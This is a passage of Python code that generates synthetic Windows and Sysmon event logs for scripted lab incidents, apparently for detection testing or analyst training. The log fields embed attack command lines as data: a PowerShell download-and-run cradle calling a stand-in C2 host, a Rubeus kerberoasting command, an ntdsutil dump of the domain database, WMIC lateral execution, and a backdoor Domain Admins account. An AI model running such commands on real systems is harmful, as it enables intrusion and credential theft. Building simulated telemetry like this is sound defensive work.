    out.append((anchor, make_4624(rng, anchor, cast.alice_suspect, win,
                                    src_ip="185.220.101.42", logon_type=10)))
    # 4672 special privileges
    out.append((anchor + timedelta(seconds=2),
                make_4672(rng, anchor + timedelta(seconds=2), cast.alice_suspect, win)))
    # Sysmon 1 powershell encoded command
    pwsh_ts = anchor + timedelta(minutes=3)
    out.append((pwsh_ts, make_sysmon_1(rng, pwsh_ts, cast.alice_suspect, win,
                                         command_line=config.ENCODED_PS_COMMAND_LINE,
                                         image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")))
    # PowerShell 4104 script block
    out.append((pwsh_ts, make_powershell_4104(rng, pwsh_ts, cast.alice_suspect, win,
                                                script_block="IEX (New-Object Net.WebClient).DownloadString('http://c2.example.bad/stage2.ps1')")))
    # Sysmon 22 DNS to c2
    dns_ts = anchor + timedelta(minutes=4)
    out.append((dns_ts, make_sysmon_22(rng, dns_ts, cast.alice_suspect, win,
                                         query_name="c2.example.bad")))
    # Sysmon 3 network to c2 IP
    net_ts = anchor + timedelta(minutes=5)
    out.append((net_ts, make_sysmon_3(rng, net_ts, cast.alice_suspect, win,
                                        dst_ip="185.220.101.42", dst_port=443)))
    # Sysmon 11 file write — sensitive doc
    file_ts = anchor + timedelta(minutes=20)
    out.append((file_ts, make_sysmon_11(rng, file_ts, cast.alice_suspect, win,
                                          target_filename=r"\\fileshare\sensitive\Q4-strategy.xlsx")))
    return out


def _emit_incident_g(rng, t0, cast):
    """Incident G: alice pivots win_ep05 -> fileshare -> sql -> dc (crown jewel)."""
    anchor = _s.incident_anchor("G", t0)
    out = []
    path = cast.lateral_path
    dc = path[-1]
    entry = path[0]
    # Kerberoasting from the entry host before the pivot (T1558.003): Rubeus asks the DC for RC4
    # service tickets of the SQL, web and backup service accounts.
    roast_ts = anchor - timedelta(minutes=6)
    out.append((roast_ts, make_sysmon_1(rng, roast_ts, cast.alice_suspect, entry,
                                         command_line=r"C:\Users\Public\Rubeus.exe kerberoast /rc4opsec /outfile:C:\Users\Public\h.txt",
                                         image=r"C:\Users\Public\Rubeus.exe",
                                         parent_image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")))
    for k, spn in enumerate(KERBEROAST_SPNS):
        t = roast_ts + timedelta(seconds=2 + k)
        out.append((t, make_4769(rng, t, cast.alice_suspect, dc, src_ip=entry.ip,
                                 service_name=spn, encryption_type="0x17")))
    for i in range(len(path) - 1):
        src, dst = path[i], path[i + 1]
        hop_ts = anchor + timedelta(minutes=10 * i)
        logon_type = 10 if i == len(path) - 2 else 3   # RDP into the DC, SMB/network earlier
        port = 3389 if logon_type == 10 else 445
        # Network connection on the source toward the destination (lateral port).
        out.append((hop_ts, make_sysmon_3(rng, hop_ts, cast.alice_suspect, src,
                                           dst_ip=dst.ip, dst_port=port)))
        # Logon recorded ON the destination, FROM the source host.
        out.append((hop_ts + timedelta(seconds=5),
                    make_4624(rng, hop_ts + timedelta(seconds=5), cast.alice_suspect, dst,
                              src_ip=src.ip, logon_type=logon_type, workstation=src.hostname)))
        # Remote-exec artifact on the destination.
        out.append((hop_ts + timedelta(seconds=8),
                    make_sysmon_1(rng, hop_ts + timedelta(seconds=8), cast.alice_suspect, dst,
                                  command_line=r"C:\Windows\System32\wbem\WMIC.exe /node:" + dst.hostname + " process call create cmd",
                                  image=r"C:\Windows\System32\wbem\WMIC.exe",
                                  parent_image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")))
    # Crown-jewel payoff: credential access on the DC.
    dc = path[-1]
    cred_ts = anchor + timedelta(minutes=10 * (len(path) - 1))
    out.append((cred_ts, make_4672(rng, cred_ts, cast.alice_suspect, dc)))
    out.append((cred_ts + timedelta(seconds=3),
                make_sysmon_1(rng, cred_ts + timedelta(seconds=3), cast.alice_suspect, dc,
                              command_line=r"ntdsutil.exe ac in ntds ifm create full C:\temp",
                              image=r"C:\Windows\System32\ntdsutil.exe",
                              parent_image=r"C:\Windows\System32\cmd.exe")))
    # Persistence on the DC (T1136.002, T1098): a backdoor domain account, a password set, and
    # membership in Domain Admins.
    backdoor = _synthetic_user(BACKDOOR_ACCOUNT, rid=9901)
    acct_ts = cred_ts + timedelta(minutes=4)
    out.append((acct_ts, make_4720(rng, acct_ts, cast.alice_suspect, backdoor, dc)))
    out.append((acct_ts + timedelta(seconds=5),
                make_4724(rng, acct_ts + timedelta(seconds=5), cast.alice_suspect, backdoor, dc)))
    out.append((acct_ts + timedelta(seconds=12),
                make_4728(rng, acct_ts + timedelta(seconds=12), cast.alice_suspect, backdoor,
                          group_name="Domain Admins", endpoint=dc)))
    return out


def _emit_incident_h(rng, t0, cast):
    """Incident H (Windows side): bob's phishing foothold + on-prem escalation.

    Entra/Azure sides of H are emitted by their own generators; here we emit the
    endpoint foothold on bob's host and the Windows 4728 group escalation.
    """
    out = []
    ig = _s.build_identity_graph(cast)
    bob = cast.bob_target
    bob_ep = cast.bob_endpoint
    bob_local = bob.upn.split("@")[0]

    # Foothold ~just after the phishing click (Incident C at 4h).
    foothold = _s.incident_anchor("C", t0) + timedelta(minutes=12)
    payload = rf"C:\Users\{bob_local}\Downloads\invoice_4837.exe"
    # Payload saved (Sysmon 11).
    out.append((foothold, make_sysmon_11(rng, foothold, bob, bob_ep, target_filename=payload)))
    # Opened/executed: outlook -> payload -> powershell (provenance chain).
    out.append((foothold + timedelta(seconds=4),
                make_sysmon_1(rng, foothold + timedelta(seconds=4), bob, bob_ep,
                              command_line=payload, image=payload,
                              parent_image=r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE")))
    out.append((foothold + timedelta(seconds=7),
                make_sysmon_1(rng, foothold + timedelta(seconds=7), bob, bob_ep,
                              command_line=config.FOOTHOLD_PS_COMMAND_LINE,
                              image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                              parent_image=payload)))
    # Beacon to the attacker infra (links Incident I).
    out.append((foothold + timedelta(seconds=20),
                make_sysmon_3(rng, foothold + timedelta(seconds=20), bob, bob_ep,
                              dst_ip=_s.IOC_IPS[0], dst_port=443)))

    # Escalation ~1h later: alice adds bob to Tier0-Admins on the DC.
    esc = _s.incident_anchor("H", t0)
    out.append((esc, make_4728(rng, esc, ig.escalation.actor, ig.escalation.target,
                               group_name=ig.escalation.group, endpoint=cast.crown_jewel)))
    return out


# Service principal names that incident G kerberoasts (RC4 service tickets).
KERBEROAST_SPNS = ("MSSQLSvc/srv-sql-01.lab.local:1433", "HTTP/srv-web-01.lab.local",
                   "backupsvc/srv-backup-01.lab.local")
BACKDOOR_ACCOUNT = "svc-adsync"
# Daily counts of normal account administration on the DC (background, not an incident).
ACCOUNT_CREATIONS_PER_DAY = 2
PASSWORD_RESETS_PER_DAY = 6
LOCKOUTS_PER_DAY = 4
LOCKOUT_THRESHOLD = 5   # failed logons before the account locks


def _synthetic_user(local_name: str, rid: int):
    """A User that is not in the cast (a new hire or a backdoor account)."""
    import config
    return _s.User(upn=f"{local_name}@{config.ORG_DOMAIN}", display_name=local_name,
                   sid=f"S-1-5-21-1465912304-2414743985-1337384068-{rid}",
                   object_id=uuid.UUID(int=rid).hex)


def _emit_account_lifecycle(rng, window_start, t0, cast) -> list[tuple[datetime, ET.Element]]:
    """Normal account administration on the DC: new hires (4720), helpdesk password resets
    (4724), and lockouts (4740) after a burst of failed logons (4625) by a user who forgot a
    password. Counts are per day of the window."""
    dc = cast.crown_jewel
    if dc is None or not cast.admin_users:
        return []
    days = max(1, round((t0 - window_start).total_seconds() / 86400))
    sampler = _temporal.sampler_for(window_start, t0)
    out: list[tuple[datetime, ET.Element]] = []
    for n in range(ACCOUNT_CREATIONS_PER_DAY * days):
        ts = sampler.sample(rng)
        new_user = _synthetic_user(f"new.hire{rng.randrange(10_000):04d}", rid=20_000 + rng.randrange(60_000))
        admin = rng.choice(cast.admin_users)
        out.append((ts, make_4720(rng, ts, admin, new_user, dc)))
        out.append((ts + timedelta(seconds=20), make_4724(rng, ts + timedelta(seconds=20), admin, new_user, dc)))
    for _ in range(PASSWORD_RESETS_PER_DAY * days):
        ts = sampler.sample(rng)
        out.append((ts, make_4724(rng, ts, rng.choice(cast.admin_users), rng.choice(cast.users), dc)))
    for _ in range(LOCKOUTS_PER_DAY * days):
        ts = sampler.sample(rng)
        user = rng.choice(cast.users)
        ep = rng.choice(cast.endpoints)
        t = ts
        for _k in range(LOCKOUT_THRESHOLD):
            out.append((t, make_4625(rng, t, user, dc, src_ip=ep.ip)))
            t = t + timedelta(seconds=rng.randint(5, 40))
        out.append((t, make_4740(rng, t, user, dc)))
    return out


def _emit_incident_d_baseline(rng, window_start, t0, cast, count) -> list[tuple[datetime, ET.Element]]:
    """Incident D baseline: spread of process/network/file events."""
    sampler = _temporal.sampler_for(window_start, t0)
    out: list[tuple[datetime, ET.Element]] = []
    for _ in range(count):
        ts = sampler.sample(rng)
        out.append(_make_random_background(rng, ts, cast))
    return out


def _emit_incident_e_ioc(rng, window_start, t0, cast, count) -> list[tuple[datetime, ET.Element]]:
    """Incident E: Sysmon 3 events to IoC IPs."""
    sampler = _temporal.sampler_for(window_start, t0)
    out: list[tuple[datetime, ET.Element]] = []
    for _ in range(count):
        ts = sampler.sample(rng)
        user = rng.choice(cast.users)
        endpoint = rng.choice(cast.endpoints)
        ioc = rng.choice(_s.IOC_IPS)
        out.append((ts, make_sysmon_3(rng, ts, user, endpoint, dst_ip=ioc, dst_port=443)))
    return out


def _emit_incident_f_exfil(rng, window_start, t0, cast, count) -> list[tuple[datetime, ET.Element]]:
    """Incident F: Sysmon 11 file events from carol reading sensitive files."""
    sampler = _temporal.sampler_for(window_start, t0)
    out: list[tuple[datetime, ET.Element]] = []
    for _ in range(count):
        ts = sampler.sample(rng)
        endpoint = rng.choice(cast.endpoints)
        target = f"\\\\fileshare\\quarterly-reports\\Q{rng.randrange(1,5)}-{rng.randrange(2024,2027)}-{rng.randrange(1000)}.xlsx"
        out.append((ts, make_sysmon_11(rng, ts, cast.carol_exfil, endpoint, target_filename=target)))
    return out
